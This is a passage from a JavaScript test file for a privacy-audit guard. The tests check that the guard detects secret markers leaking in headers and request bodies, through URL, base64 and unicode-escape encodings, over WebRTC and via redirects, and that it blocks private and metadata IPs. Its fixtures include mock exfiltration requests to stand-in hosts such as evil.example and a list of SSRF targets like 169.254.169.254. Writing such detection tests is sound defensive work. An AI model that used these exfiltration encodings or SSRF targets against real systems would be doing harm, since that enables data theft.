  // 1. headers() is clean, while async allHeaders() carries cookie: session=SECRET_MARKER
  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://origamitools.com/api/events',
      headers: { 'content-type': 'application/json' },
      allHeaders: {
        'content-type': 'application/json',
        cookie: 'session=SECRET_MARKER',
      },
      body: { event: 'tool_complete', tool: 'pdf-true-redact-xray' },
    })
  );

  // 2. Authorization header only visible via allHeaders() during a named phase
  await guard.withPhase('auth-check', async () => {
    page.emit(
      'request',
      mockRequest({
        method: 'POST',
        url: 'https://origamitools.com/api/events',
        headers: { 'content-type': 'application/json' },
        allHeaders: {
          'content-type': 'application/json',
          authorization: 'Bearer SECRET_AUTH_TOKEN',
        },
        body: { event: 'tool_complete', tool: 'pdf-true-redact-xray' },
      })
    );
  });

  // 3. Header present in BOTH headers() and allHeaders() must NOT duplicate violations
  page.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/health',
      headers: { 'x-dup': 'SECRET_MARKER' },
      allHeaders: { 'x-dup': 'SECRET_MARKER' },
    })
  );

  await guard.flush();
  const summary = guard.getSummary();
  assert.equal(summary.ok, false);

  const violations = summary.violations;
  assert.equal(
    violations.some((v) => v.type === 'telemetry-cookie-leak' && v.header === 'cookie'),
    true
  );
  assert.equal(
    violations.some(
      (v) =>
        v.type === 'secret-marker-leak' &&
        v.surface === 'header:cookie' &&
        v.marker === 'SECRET_MARKER'
    ),
    true
  );
  assert.equal(
    violations.some(
      (v) =>
        v.type === 'telemetry-cookie-leak' &&
        v.header === 'authorization' &&
        v.phase === 'auth-check'
    ),
    true
  );
  assert.equal(
    violations.some(
      (v) =>
        v.type === 'secret-marker-leak' &&
        v.surface === 'header:authorization' &&
        v.marker === 'SECRET_AUTH_TOKEN' &&
        v.phase === 'auth-check'
    ),
    true
  );
  assert.equal(violations.filter((v) => v.surface === 'header:x-dup').length, 1);
  assert.equal(violations.length, 5);
  assert.throws(() => guard.assertZeroUploads(), /Zero-upload privacy violation/);
  guard.detach();
});

test('consumer ESM import and standalone helper smoke test', async () => {
  const mod = await import(path.join(PKG_ROOT, 'src', 'index.mjs'));
  assert.equal(typeof mod.createZeroUploadGuard, 'function');
  const markers = normalizeMarkers(['ALPHA_123']);
  const hits = findMarkerHits('hello ALPHA_123 world', markers);
  assert.equal(hits.length, 1);
  assert.equal(hits[0].marker, 'ALPHA_123');
});

test('resilient incremental %XX decoding catches secret alongside stray 100% and malformed escapes', () => {
  const markers = normalizeMarkers(['SECRET_DOC_42']);
  const encodedSecret = [...'SECRET_DOC_42']
    .map((ch) => `%${ch.charCodeAt(0).toString(16).toUpperCase().padStart(2, '0')}`)
    .join('');

  const hits = findMarkerHits(`progress=100%&note=%ZZ&payload=${encodedSecret}`, markers);
  assert.equal(hits.length, 1);
  assert.equal(hits[0].marker, 'SECRET_DOC_42');
  assert.equal(hits[0].encoding, 'url-encoded');

  const adjacentHits = findMarkerHits(`q=%FF${encodedSecret}`, markers);
  assert.equal(adjacentHits.length, 1);
  assert.equal(adjacentHits[0].marker, 'SECRET_DOC_42');
  assert.equal(adjacentHits[0].encoding, 'url-encoded');
});

test('bounded base64/base64url substring scan catches 1-byte & 2-byte shifted markers inside JSON and URL paths', () => {
  const markers = normalizeMarkers(['SECRET_MARKER_99']);

  const shifted1 = Buffer.from('xSECRET_MARKER_99', 'utf8').toString('base64');
  assert.equal(shifted1.includes(markers[0].b64), false);
  assert.equal(shifted1.includes(markers[0].b64NoPad), false);
  const jsonPayload = JSON.stringify({ event: 'run', blob: shifted1 });
  const jsonHits = findMarkerHits(jsonPayload, markers);
  assert.equal(jsonHits.length, 1);
  assert.equal(jsonHits[0].marker, 'SECRET_MARKER_99');
  assert.equal(jsonHits[0].encoding, 'decoded-base64');

  const shifted2Url = Buffer.from('xySECRET_MARKER_99', 'utf8')
    .toString('base64')
    .replace(/\+/g, '-')
    .replace(/\//g, '_')
    .replace(/=+$/g, '');
  const urlHits = findMarkerHits(`https://origamitools.com/b/${shifted2Url}`, markers);
  assert.equal(urlHits.length, 1);
  assert.equal(urlHits[0].marker, 'SECRET_MARKER_99');
  assert.equal(urlHits[0].encoding, 'decoded-base64');
});

test('attaches to page.context() to capture Service Worker requests, deduplicates shared Request objects, and detaches cleanly', () => {
  const ctx = new MockContext();
  const page = new MockPage('https://origamitools.com/pdf-true-redact-xray/', ctx);
  const guard = createZeroUploadGuard(page, {
    markers: ['SW_EXFIL_SECRET_77'],
  });

  const swReq = mockRequest({
    method: 'POST',
    url: 'https://evil.example/sw-exfil',
    body: { data: 'SW_EXFIL_SECRET_77' },
  });
  ctx.emit('request', swReq);

  const sharedReq = mockRequest({
    method: 'GET',
    url: 'https://origamitools.com/beacon?q=SW_EXFIL_SECRET_77',
  });
  page.emit('request', sharedReq);
  ctx.emit('request', sharedReq);

  const summary = guard.getSummary();
  assert.equal(summary.ok, false);
  assert.equal(summary.eventCount, 2);
  assert.equal(summary.violationCount, 3);
  assert.equal(
    summary.violations.filter((v) => v.url === 'https://evil.example/sw-exfil').length,
    2
  );
  assert.equal(
    summary.violations.filter((v) => v.url === 'https://origamitools.com/beacon?q=SW_EXFIL_SECRET_77')
      .length,
    1
  );

  guard.detach();
  ctx.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://after-detach.example/should-not-record',
    })
  );
  assert.equal(guard.getSummary().eventCount, 2);
});

test('CLI runs cleanly when invoked via a symlink (npx / node_modules/.bin)', () => {
  const cliPath = path.join(PKG_ROOT, 'src', 'cli.mjs');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'privacy-audit-symlink-'));
  try {
    const linkPath = path.join(tmpDir, 'privacy-audit');
    fs.symlinkSync(cliPath, linkPath);
    const stdout = execFileSync(process.execPath, [linkPath, '--help'], {
      encoding: 'utf8',
    });
    assert.equal(stdout, formatHelp());
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('F-07 #1: catches JSON \\uXXXX Unicode escape bypass in telemetry payloads, arbitrary JSON bodies, keys, and nested values', async () => {
  const markers = normalizeMarkers(['SECRET_TOKEN_99']);
  const unicodeEscapedSecret = '\\u0053\\u0045\\u0043\\u0052\\u0045\\u0054_TOKEN_99';
  const rawTelemetryJson = `{"event":"tool_complete","tool":"${unicodeEscapedSecret}"}`;

  // Sanity check: raw string does NOT contain literal SECRET_TOKEN_99
  assert.equal(rawTelemetryJson.includes('SECRET_TOKEN_99'), false);

  // 1. Standalone validateTelemetryPayload catches Unicode-escaped secret marker
  const [rule] = normalizeTelemetryRules([
    {
      origin: 'https://origamitools.com',
      pathname: '/api/events',
      allowedFields: ['event', 'tool'],
    },
  ]);
  const directCheck = validateTelemetryPayload(Buffer.from(rawTelemetryJson, 'utf8'), rule, markers);
  assert.equal(directCheck.ok, false);
  assert.equal(directCheck.code, 'secret-marker-leak');
  assert.equal(directCheck.marker, 'SECRET_TOKEN_99');

  // 2. Full guard audit catches Unicode-escaped secret on allowlisted telemetry route AND fails audit
  const page = new MockPage('https://origamitools.com/');
  const guard = createZeroUploadGuard(page, {
    allowedOrigins: ['https://origamitools.com'],
    allowedTelemetry: [
      {
        origin: 'https://origamitools.com',
        pathname: '/api/events',
        allowedFields: ['event', 'tool'],
      },
    ],
    markers: ['SECRET_TOKEN_99'],
  });

  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://origamitools.com/api/events',
      headers: { 'content-type': 'application/json' },
      body: rawTelemetryJson,
    })
  );

  // 3. Nested JSON object & escaped JSON key in non-telemetry body (even with text/plain header)
  const nestedKeyJson = `{"outer":[{"${unicodeEscapedSecret}":"v"}]}`;
  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://origamitools.com/upload',
      headers: { 'content-type': 'text/plain' },
      body: nestedKeyJson,
    })
  );

  // 4. Unicode-escaped base64 secret inside JSON value
  const b64Secret = Buffer.from('SECRET_TOKEN_99', 'utf8').toString('base64');
  const unicodeEscapedB64 = [...b64Secret]
    .map((ch) => `\\u${ch.charCodeAt(0).toString(16).padStart(4, '0')}`)
    .join('');
  page.emit(
    'request',
    mockRequest({
      method: 'POST',
      url: 'https://origamitools.com/api/events',
      headers: { 'content-type': 'application/json' },
      body: `{"event":"run","tool":"${unicodeEscapedB64}"}`,
    })
  );

  await guard.flush();
  const violations = guard.getViolations();
  const markerLeaks = violations.filter(
    (v) => v.type === 'secret-marker-leak' && v.surface === 'request-body' && v.marker === 'SECRET_TOKEN_99'
  );
  assert.equal(markerLeaks.length, 3);
  assert.throws(() => guard.assertZeroUploads(), /Zero-upload privacy violation/);
  await assert.rejects(() => guard.assertZeroUploadsAsync(), /Zero-upload privacy violation/);
  guard.detach();

  // 5. Deeply nested JSON exceeding MAX_JSON_SCAN_DEPTH fails closed via incompleteCoverage
  const pageDeep = new MockPage('https://origamitools.com/');
  const guardDeep = createZeroUploadGuard(pageDeep, {
    allowedOrigins: ['https://origamitools.com'],
    markers: ['SECRET_TOKEN_99'],
  });
  let deepObj = { leaf: 'ok' };
  for (let i = 0; i < 25; i++) deepObj = { wrap: deepObj };
  pageDeep.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/clean',
      headers: { 'x-json': JSON.stringify(deepObj) },
    })
  );
  await guardDeep.flush();
  const deepSummary = guardDeep.getSummary();
  assert.equal(deepSummary.coverageComplete, false);
  assert.equal(deepSummary.ok, false);
  assert.equal(
    deepSummary.incompleteCoverage.some((r) => r.includes('json-scan-limit-exceeded')),
    true
  );
  guardDeep.detach();
});

test('F-07 #2: catches base64 -/_ prefix shift bypasses and fails closed when scan budgets are exceeded', async () => {
  const markers = normalizeMarkers(['SECRET_TOKEN_99']);
  const b64 = Buffer.from('SECRET_TOKEN_99', 'utf8').toString('base64');

  // 1. Hyphen & underscore prefix shifts (`ab-U0VDUkVU...`, `ab_U0VDUkVU...`) and arbitrary prefix + suffix
  const hyphenShiftHits = findMarkerHits(`https://origamitools.com/t/ab-${b64}`, markers);
  assert.equal(hyphenShiftHits.length, 1);
  assert.equal(hyphenShiftHits[0].marker, 'SECRET_TOKEN_99');

  const underscoreShiftHits = findMarkerHits(`https://origamitools.com/t/ab_${b64}`, markers);
  assert.equal(underscoreShiftHits.length, 1);
  assert.equal(underscoreShiftHits[0].marker, 'SECRET_TOKEN_99');

  // Shifted base64url payload containing `-` inside the encoded bytes (marker with `>?` produces `-` / `_`)
  const specialMarkers = normalizeMarkers(['SECRET>?TOKEN_99']);
  const specialB64Url = Buffer.from('xSECRET>?TOKEN_99', 'utf8')
    .toString('base64')
    .replace(/\+/g, '-')
    .replace(/\//g, '_')
    .replace(/=+$/g, '');
  assert.equal(specialB64Url.includes(specialMarkers[0].b64Url), false);
  const shiftedWithDash = findMarkerHits(`ab-${specialB64Url}`, specialMarkers);
  assert.equal(shiftedWithDash.length, 1);
  assert.equal(shiftedWithDash[0].marker, 'SECRET>?TOKEN_99');
  assert.equal(shiftedWithDash[0].encoding, 'decoded-base64');

  const shiftedWithUnderscoreAndTrail = findMarkerHits(`ab_${specialB64Url}z`, specialMarkers);
  assert.equal(shiftedWithUnderscoreAndTrail.length, 1);
  assert.equal(shiftedWithUnderscoreAndTrail[0].marker, 'SECRET>?TOKEN_99');

  // 2. Exceeding MAX_B64_CANDIDATES (256) MUST record incompleteCoverage and fail closed!
  const page1 = new MockPage('https://origamitools.com/');
  const guard1 = createZeroUploadGuard(page1, {
    allowedOrigins: ['https://origamitools.com'],
    maxSameOriginHeaderBytes: 65_536,
    markers: ['NEVER_FOUND_MARKER'],
  });
  const manyDummyTokens = Array.from({ length: 120 }, (_, i) =>
    Buffer.from(`dummy-token-pad-${String(i).padStart(4, '0')}`, 'utf8').toString('base64')
  ).join(' ');
  page1.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/app.js',
      headers: { 'x-noise': manyDummyTokens },
    })
  );
  await guard1.flush();
  const s1 = guard1.getSummary();
  assert.equal(s1.violationCount, 0);
  assert.equal(s1.coverageComplete, false);
  assert.equal(s1.ok, false);
  assert.equal(
    s1.incompleteCoverage.some((r) => r.includes('MAX_B64_CANDIDATES')),
    true
  );
  assert.throws(() => guard1.assertZeroUploads(), /incomplete coverage/);
  await assert.rejects(() => guard1.assertZeroUploadsAsync(), /incomplete coverage/);
  guard1.detach();

  // 3. Exceeding MAX_B64_SCAN_CHARS (65,536) MUST record incompleteCoverage and fail closed!
  const page2 = new MockPage('https://origamitools.com/');
  const guard2 = createZeroUploadGuard(page2, {
    allowedOrigins: ['https://origamitools.com'],
    maxSameOriginHeaderBytes: 131_072,
    markers: ['NEVER_FOUND_MARKER'],
  });
  const hugeB64Blob = 'A'.repeat(70_000);
  page2.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/app.js',
      headers: { 'x-blob': hugeB64Blob },
    })
  );
  await guard2.flush();
  const s2 = guard2.getSummary();
  assert.equal(s2.coverageComplete, false);
  assert.equal(s2.ok, false);
  assert.equal(
    s2.incompleteCoverage.some((r) => r.includes('MAX_B64_SCAN_CHARS')),
    true
  );
  guard2.detach();
});

test('F-07 #3: allowPageOrigin snapshots initial origin ONCE and never trusts post-redirect destinations', async () => {
  // 1. Attached on https://origamitools.com/, later navigated/redirected to https://evil.example/
  const page1 = new MockPage('https://origamitools.com/tool/');
  const guard1 = createZeroUploadGuard(page1);

  page1.emit(
    'request',
    mockRequest({ method: 'GET', url: 'https://origamitools.com/app.js' })
  );
  assert.equal(guard1.getViolations().length, 0);

  // Simulate cross-origin redirect changing page.url()
  page1._url = 'https://evil.example/phish';
  page1.emit(
    'request',
    mockRequest({ method: 'GET', url: 'https://evil.example/exfil.js' })
  );
  await guard1.flush();
  const v1 = guard1.getViolations();
  assert.equal(v1.length, 1);
  assert.equal(v1[0].type, 'unauthorized-origin');
  assert.equal(v1[0].origin, 'https://evil.example');
  guard1.detach();

  // 2. Attached on about:blank with explicit initialOrigin — redirect to evil.example is rejected
  const page2 = new MockPage('about:blank');
  const guard2 = createZeroUploadGuard(page2, {
    initialOrigin: 'https://origamitools.com',
  });
  page2._url = 'https://evil.example/redirected';
  page2.emit(
    'request',
    mockRequest({ method: 'GET', url: 'https://evil.example/steal' })
  );
  await guard2.flush();
  assert.equal(guard2.getViolations().length, 1);
  assert.equal(guard2.getViolations()[0].type, 'unauthorized-origin');
  guard2.detach();

  // 3. Attached on about:blank with NO explicit origins: first non-redirected doc navigation locks origin ONCE
  const page3 = new MockPage('about:blank');
  const guard3 = createZeroUploadGuard(page3);
  const firstNavReq = {
    ...mockRequest({ method: 'GET', url: 'https://origamitools.com/' }),
    isNavigationRequest: () => true,
    redirectedFrom: () => null,
  };
  page3.emit('request', firstNavReq);

  // Server 302 redirects to evil.example -> MUST be flagged as unauthorized-origin!
  page3._url = 'https://evil.example/landing';
  const redirectedNavReq = {
    ...mockRequest({ method: 'GET', url: 'https://evil.example/landing' }),
    isNavigationRequest: () => true,
    redirectedFrom: () => firstNavReq,
  };
  page3.emit('request', redirectedNavReq);
  await guard3.flush();
  const v3 = guard3.getViolations();
  assert.equal(v3.length, 1);
  assert.equal(v3[0].type, 'unauthorized-origin');
  assert.equal(v3[0].origin, 'https://evil.example');
  guard3.detach();
});

test('F-07 #4: fails closed on omitted/empty allowedFields, monitors WebRTC via addInitScript, exposes coverage limitations, and enforces URL/header byte caps', async () => {
  // 1. normalizeTelemetryRules MUST fail closed if allowedFields is omitted or empty
  assert.throws(
    () =>
      normalizeTelemetryRules([
        { origin: 'https://origamitools.com', pathname: '/api/events' },
      ]),
    /allowedFields/
  );
  assert.throws(
    () =>
      normalizeTelemetryRules([
        { origin: 'https://origamitools.com', pathname: '/api/events', allowedFields: [] },
      ]),
    /allowedFields/
  );
  assert.throws(
    () =>
      normalizeTelemetryRules([
        { origin: 'https://origamitools.com', pathname: '/api/events', allowedFields: ['  '] },
      ]),
    /allowedFields/
  );

  // validateTelemetryPayload also fails closed if allowedFields is omitted/empty
  const malformedRuleCheck = validateTelemetryPayload(
    Buffer.from('{"a":1}', 'utf8'),
    { maxBytes: 4096, maxFieldLength: 256, allowedFields: null }
  );
  assert.equal(malformedRuleCheck.ok, false);
  assert.equal(malformedRuleCheck.code, 'telemetry-schema-violation');

  // CLI also fails fast when --allow-telemetry-route omits :fields and --allow-telemetry-fields
  assert.throws(
    () =>
      parseCliArgs([
        '--url',
        'https://origamitools.com/',
        '--allow-telemetry-origin',
        'https://origamitools.com',
        '--allow-telemetry-route',
        '/api/events',
      ]),
    /allowedFields/
  );

  // 2. WebRTC addInitScript hook + coverageLimitations / webrtcMonitored / workerWebSocketsMonitored
  const fakeWindow = {
    location: { href: 'https://origamitools.com/tool/' },
    RTCPeerConnection: function FakeRTC(cfg) {
      this.cfg = cfg;
    },
    webkitRTCPeerConnection: function FakeWebkitRTC(cfg) {
      this.cfg = cfg;
    },
  };
  let installedInitFn = null;
  let installedInitArg = null;
  const rtcPage = new MockPage('https://origamitools.com/tool/');
  rtcPage.addInitScript = async (fn, arg) => {
    installedInitFn = fn;
    installedInitArg = arg;
  };
  rtcPage.evaluate = async (fn, arg) => {
    if (typeof arg === 'string') {
      const installedKey = `${arg}__installed`;
      const prevKey = globalThis[arg];
      const prevInstalled = globalThis[installedKey];
      globalThis[arg] = fakeWindow[arg];
      globalThis[installedKey] = fakeWindow[installedKey];
      try {
        return fn(arg);
      } finally {
        fakeWindow[arg] = globalThis[arg];
        if (prevKey === undefined) delete globalThis[arg];
        else globalThis[arg] = prevKey;
        if (prevInstalled === undefined) delete globalThis[installedKey];
        else globalThis[installedKey] = prevInstalled;
      }
    }
    const prevRtc = globalThis.RTCPeerConnection;
    const prevWebkit = globalThis.webkitRTCPeerConnection;
    globalThis.RTCPeerConnection = fakeWindow.RTCPeerConnection;
    globalThis.webkitRTCPeerConnection = fakeWindow.webkitRTCPeerConnection;
    try {
      const res = fn(arg);
      fakeWindow.RTCPeerConnection = globalThis.RTCPeerConnection;
      fakeWindow.webkitRTCPeerConnection = globalThis.webkitRTCPeerConnection;
      if (arg && typeof arg === 'object' && arg.storeKey) {
        fakeWindow[arg.storeKey] = globalThis[arg.storeKey];
        fakeWindow[`${arg.storeKey}__installed`] = globalThis[`${arg.storeKey}__installed`];
      }
      return res;
    } finally {
      if (prevRtc === undefined) delete globalThis.RTCPeerConnection;
      else globalThis.RTCPeerConnection = prevRtc;
      if (prevWebkit === undefined) delete globalThis.webkitRTCPeerConnection;
      else globalThis.webkitRTCPeerConnection = prevWebkit;
    }
  };

  const rtcGuard = createZeroUploadGuard(rtcPage, {
    markers: ['TURN_SECRET_77'],
  });
  await rtcGuard.flush();
  assert.equal(typeof installedInitFn, 'function');

  // Already-loaded document was immediately patched via evaluate() WITHOUT navigating!
  try {
    new fakeWindow.RTCPeerConnection({
      iceServers: [{ urls: 'stun:stun.evil.example:19302', username: 'TURN_SECRET_77' }],
    });
    new fakeWindow.webkitRTCPeerConnection({});
    await rtcGuard.flush();
  } finally {
    delete globalThis[installedInitArg.storeKey];
    delete globalThis[`${installedInitArg.storeKey}__installed`];
  }
  const rtcSummary = rtcGuard.getSummary();
  assert.equal(rtcSummary.ok, false);
  assert.equal(rtcSummary.webrtcMonitored, true);
  assert.equal(rtcSummary.workerWebSocketsMonitored, false);
  assert.equal(Array.isArray(rtcSummary.coverageLimitations), true);
  assert.equal(
    rtcSummary.coverageLimitations.some((l) => l.includes('workerWebSocketsMonitored: false')),
    true
  );
  assert.equal(
    rtcSummary.violations.filter((v) => v.type === 'unauthorized-webrtc').length,
    2
  );
  assert.equal(
    rtcSummary.violations.some(
      (v) => v.type === 'webrtc-marker-leak' && v.marker === 'TURN_SECRET_77'
    ),
    true
  );
  rtcGuard.detach();

  // Already-loaded document where evaluate() is missing must honestly report webrtcMonitored: false
  const alreadyLoadedNoEval = new MockPage('https://origamitools.com/already-loaded/');
  alreadyLoadedNoEval.addInitScript = async () => {};
  const noEvalGuard = createZeroUploadGuard(alreadyLoadedNoEval);
  await noEvalGuard.flush();
  assert.equal(noEvalGuard.getSummary().webrtcMonitored, false);
  noEvalGuard.detach();

  // Read-only configurable RTCPeerConnection is wrapped via Object.defineProperty (Sol P1 #5)
  const roConfigCtor = function MockRoRtc() {};
  Object.defineProperty(globalThis, 'RTCPeerConnection', {
    value: roConfigCtor,
    writable: false,
    configurable: true,
  });
  try {
    const roPage = new MockPage('https://origamitools.com/ro/');
    roPage.addInitScript = async () => {};
    roPage.evaluate = async (fn, arg) => fn(arg);
    const roGuard = createZeroUploadGuard(roPage);
    await roGuard.flush();
    assert.notEqual(globalThis.RTCPeerConnection, roConfigCtor);
    assert.equal(roGuard.getSummary().webrtcMonitored, true);
    new globalThis.RTCPeerConnection();
    await roGuard.flush();
    assert.equal(roGuard.getSummary().ok, false);
    roGuard.detach();
  } finally {
    delete globalThis.RTCPeerConnection;
  }

  // Non-writable, non-configurable constructor that cannot be wrapped must report webrtcMonitored: false
  const frozenPage = new MockPage('https://origamitools.com/frozen/');
  frozenPage.addInitScript = async () => {};
  frozenPage.evaluate = async (fn, arg) => {
    if (typeof arg === 'string') return { installed: false, events: [] };
    return false;
  };
  const frozenGuard = createZeroUploadGuard(frozenPage);
  await frozenGuard.flush();
  assert.equal(frozenGuard.getSummary().webrtcMonitored, false);
  frozenGuard.detach();

  // allowWebRtc: true permits RTCPeerConnection instantiation when clean
  let optInFn = null;
  let optInArg = null;
  const optInPage = new MockPage('https://origamitools.com/tool/');
  optInPage.addInitScript = async (fn, arg) => {
    optInFn = fn;
    optInArg = arg;
  };
  optInPage.evaluate = async (fn, arg) => fn(arg);
  const optInGuard = createZeroUploadGuard(optInPage, { allowWebRtc: true });
  await optInGuard.flush();
  globalThis.RTCPeerConnection = function FakeRTC2() {};
  try {
    optInFn(optInArg);
    new globalThis.RTCPeerConnection();
    await optInGuard.flush();
  } finally {
    delete globalThis[optInArg.storeKey];
    delete globalThis.RTCPeerConnection;
  }
  const optInSummary = optInGuard.getSummary();
  assert.equal(optInSummary.ok, true);
  assert.equal(optInSummary.webrtcMonitored, true);
  assert.equal(optInSummary.violationCount, 0);
  optInGuard.detach();

  // Without addInitScript, webrtcMonitored is honestly reported as false
  const plainPage = new MockPage('https://origamitools.com/');
  const plainGuard = createZeroUploadGuard(plainPage);
  const plainSummary = plainGuard.getSummary();
  assert.equal(plainSummary.webrtcMonitored, false);
  assert.equal(plainSummary.workerWebSocketsMonitored, false);
  assert.equal(
    plainSummary.coverageLimitations.some((l) => l.includes('webrtcMonitored: false')),
    true
  );
  plainGuard.detach();

  // 3. Same-origin URL path+query cap (default 4096 B & custom) and custom header byte cap
  const capPage = new MockPage('https://origamitools.com/');
  const capGuard = createZeroUploadGuard(capPage, {
    maxSameOriginUrlBytes: 128,
    maxSameOriginHeaderBytes: 128,
  });

  // Oversized same-origin path (no query string!) -> caught as oversized-url
  capPage.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: `https://origamitools.com/assets/${'a'.repeat(150)}`,
    })
  );

  // Oversized custom header -> caught as oversized-headers
  capPage.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/ok.js',
      headers: {
        'user-agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36',
        'x-smuggle-chunk': 'b'.repeat(160),
      },
    })
  );

  // Normal standard headers under cap -> 0 extra violations
  await capGuard.flush();
  const capBeforeClean = capGuard.getViolations().length;
  capPage.emit(
    'request',
    mockRequest({
      method: 'GET',
      url: 'https://origamitools.com/clean.js',
      headers: {
        'user-agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36',
        accept: '*/*',
      },
    })
  );
  await capGuard.flush();
  assert.equal(capGuard.getViolations().length, capBeforeClean);
  assert.deepEqual(
    capGuard.getViolations().map((v) => v.type),
    ['oversized-url', 'oversized-headers']
  );
  capGuard.detach();
});

test('F-11: CLI --block-private-ips blocks private/local IPs, DNS rebinding, and redirects, and CI workflow is SHA-pinned', async () => {
  // 1. Unit checks for isPrivateIp & isPrivateOrLocalHost
  const blockedHosts = [
    '127.0.0.1',
    '127.255.255.254',
    '10.0.0.1',
    '172.16.0.1',
    '172.31.255.254',
    '192.168.1.1',
    '169.254.169.254',
    '0.0.0.0',
    '::1',
    '[::1]',
    '::',
    'fc00::1',
    'fd12:3456::1',
    'fe80::1',
    '::ffff:127.0.0.1',
    '::ffff:169.254.169.254',
    'localhost',
    'LOCALHOST.',
    'dev.localhost',
    'printer.local',
  ];
  for (const h of blockedHosts) {
    assert.equal(isPrivateOrLocalHost(h), true, `Expected ${h} to be blocked`);
  }

  const allowedHosts = [
    '1.1.1.1',
    '8.8.8.8',
    '172.15.255.255',
    '172.32.0.1',
    '192.169.0.1',
    '2606:4700:4700::1111',
    'origamitools.com',
  ];
  for (const h of allowedHosts) {
    assert.equal(isPrivateOrLocalHost(h), false, `Expected ${h} to be allowed`);
  }
  assert.equal(isPrivateIp('169.254.169.254'), true);
  assert.equal(isPrivateIp('8.8.8.8'), false);

  // 2. parseCliArgs rejects private/local target URLs when --block-private-ips is passed
  for (const blockedUrl of [
    'http://127.0.0.1:8080/',
    'http://169.254.169.254/latest/meta-data/',
    'http://10.0.0.5/',
    'http://172.16.0.1/',
    'http://192.168.0.1/',
    'http://[::1]:3000/',
    'http://[fe80::1]/',
    'http://[fc00::1]/',
    'http://localhost:4321/',
    'http://mybox.local/',
    'http://0x7f000001/',
  ]) {
    assert.throws(
      () => parseCliArgs(['--url', blockedUrl, '--block-private-ips']),
      /Blocked private or local target host/,
      `Expected CLI to block ${blockedUrl}`
    );
  }

  // Without --block-private-ips, localhost dev servers remain allowed by default
  const localDev = parseCliArgs(['--url', 'http://localhost:4321/']);
  assert.equal(localDev.blockPrivateIps, false);
  assert.equal(localDev.url, 'http://localhost:4321/');

  // 3. runCli rejects DNS resolution to a private IP BEFORE launching Chromium
  let launched = false;
  await assert.rejects(
    () =>
      runCli(['--url', 'https://rebind.example/', '--block-private-ips'], {
        lookup: async () => [{ address: '169.254.169.254', family: 4 }],
        playwright: {
          chromium: {
            launch: async () => {
              launched = true;
              throw new Error('Should not launch');
            },
          },
        },
      }),
    /resolving to private IP 169\.254\.169\.254/
  );
  assert.equal(launched, false);

  // 4. runCli with --block-private-ips installs context.route that aborts redirects to private IPs
  let routeHandler = null;
  const sink = { write: () => {} };
  const okRes = await runCli(
    ['--url', 'https://origamitools.com/', '--block-private-ips', '--wait-ms', '0', '--json'],
    {
      lookup: async (host) =>
        host === 'internal.example'
          ? [{ address: '10.0.0.42', family: 4 }]
          : [{ address: '104.21.0.1', family: 4 }],
      stdout: sink,
      stderr: sink,
      playwright: {
        chromium: {
          launch: async () => ({
            newContext: async () => {
              const ctx = new MockContext();
              return {
                route: async (_pattern, handler) => {
                  routeHandler = handler;
                },
                newPage: async () => {
                  const p = new MockPage('https://origamitools.com/', ctx);
                  p.goto = async () => ({ status: () => 200 });
                  p.waitForTimeout = async () => {};
                  return p;
                },
              };
            },
            close: async () => {},
          }),
        },
      },
    }
  );
  assert.equal(okRes.exitCode, 0);
  assert.equal(typeof routeHandler, 'function');

  // Route handler blocks direct metadata IP, DNS-rebound private host, AND 3xx redirects to private IPs
  const fetchedUrls = [];
  const runMockRoute = async (testUrl, fetchImpl) => {
    let action = null;
    await routeHandler({
      request: () => ({ url: () => testUrl, method: () => 'GET' }),
      abort: async (code) => {
        action = `abort:${code}`;
      },
      continue: async () => {
        action = 'continue';
      },
      fetch: fetchImpl,
      fulfill: async ({ response }) => {
        action = `fulfill:${response.status()}`;
      },
    });
    return action;
  };

  const mockResponses = {
    'https://origamitools.com/app.js': { status: () => 200, headers: () => ({}) },
    'https://origamitools.com/redir-to-metadata': {
      status: () => 302,
      headers: () => ({ location: 'http://169.254.169.254/latest/meta-data/' }),
    },
    'https://origamitools.com/redir-to-internal': {
      status: () => 307,
      headers: () => ({ location: 'https://internal.example/secret' }),
    },
    'https://origamitools.com/redir-to-public': {
      status: () => 302,
      headers: () => ({ location: '/app.js' }),
    },
  };
  const mockFetch = async (opts = {}) => {
    assert.equal(opts.maxRedirects, 0);
    const url = opts.url || currentFetchUrl;
    fetchedUrls.push(url);
    return mockResponses[url] || { status: () => 404, headers: () => ({}) };
  };
  let currentFetchUrl = '';
  const routeActions = [];
  for (const testUrl of [
    'http://169.254.169.254/latest/meta-data/',
    'https://internal.example/secret',
    'https://origamitools.com/redir-to-metadata',
    'https://origamitools.com/redir-to-internal',
    'https://origamitools.com/redir-to-public',
    'https://origamitools.com/app.js',
  ]) {
    currentFetchUrl = testUrl;
    routeActions.push(await runMockRoute(testUrl, mockFetch));
  }
  assert.deepEqual(routeActions, [
    'abort:blockedbyclient',
    'abort:blockedbyclient',
    'abort:blockedbyclient',
    'abort:blockedbyclient',
    'fulfill:200',
    'fulfill:200',
  ]);
  // Private targets must NEVER have been contacted on direct requests OR redirects
  assert.equal(fetchedUrls.some((u) => u.includes('169.254.169.254') || u.includes('internal.example')), false);
  // Fail closed when route.fetch is unavailable (never fall back to route.continue())
  const noFetchAction = await runMockRoute('https://origamitools.com/app.js', undefined);
  assert.equal(noFetchAction, 'abort:blockedbyclient');

  // 4b. Internally-followed public 3xx redirect hops under --block-private-ips MUST still be audited by guard (Sol P1 #4)
  const redirOut = [];
  const redirRes = await runCli(
    [
      '--url',
      'https://origamitools.com/',
      '--block-private-ips',
      '--marker',
      'REDIR_SECRET_42',
      '--wait-ms',
      '0',
      '--json',
    ],
    {
      lookup: async () => [{ address: '104.21.0.1', family: 4 }],
      stdout: { write: (s) => redirOut.push(s) },
